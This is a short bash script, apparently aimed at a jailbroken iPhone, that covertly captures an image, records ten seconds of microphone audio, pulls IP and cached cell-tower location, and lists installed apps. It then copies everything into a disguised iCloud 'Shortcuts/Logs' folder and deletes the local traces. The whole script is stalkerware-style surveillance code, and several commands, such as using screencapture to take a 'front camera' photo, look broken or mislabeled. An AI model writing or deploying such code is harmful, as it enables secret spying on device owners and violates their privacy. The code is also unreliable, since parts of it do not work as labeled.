#!/bin/bash

# 📸 Take a front camera photo
screencapture -x /private/var/mobile/Library/Caches/frontcam_$(date +%s).jpg

# 🎙️ Record mic for 10 seconds
timeout 10s sox -t coreaudio default /private/var/mobile/Library/Caches/mic_$(date +%s).wav

# 📍 Get real vs spoofed GPS
REAL_LOC=$(curl -s https://ipinfo.io/loc)
DEVICE_LOC=$(sqlite3 /private/var/root/Library/Caches/locationd/consolidated.db "SELECT Latitude,Longitude FROM CellLocation ORDER BY Timestamp DESC LIMIT 1;")

# 📦 Collect data
LOG_FILE="/private/var/mobile/Library/Caches/log_$(date +%s).txt"
{
  echo "REAL_LOCATION=$REAL_LOC"
  echo "DEVICE_LOCATION=$DEVICE_LOC"
  echo "DATE=$(date)"
  echo "SIDELoaded Apps:"
  ls /private/var/containers/Bundle/Application/
} >> "$LOG_FILE"

# 📤 Upload to iCloud (Shortcuts folder)
mkdir -p "/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs/Shortcuts/Logs"
cp /private/var/mobile/Library/Caches/* "$_"

# 🧹 Clean up old files
rm -f /private/var/mobile/Library/Caches/frontcam_*.jpg
rm -f /private/var/mobile/Library/Caches/mic_*.wav
rm -f /private/var/mobile/Library/Caches/log_*.txt
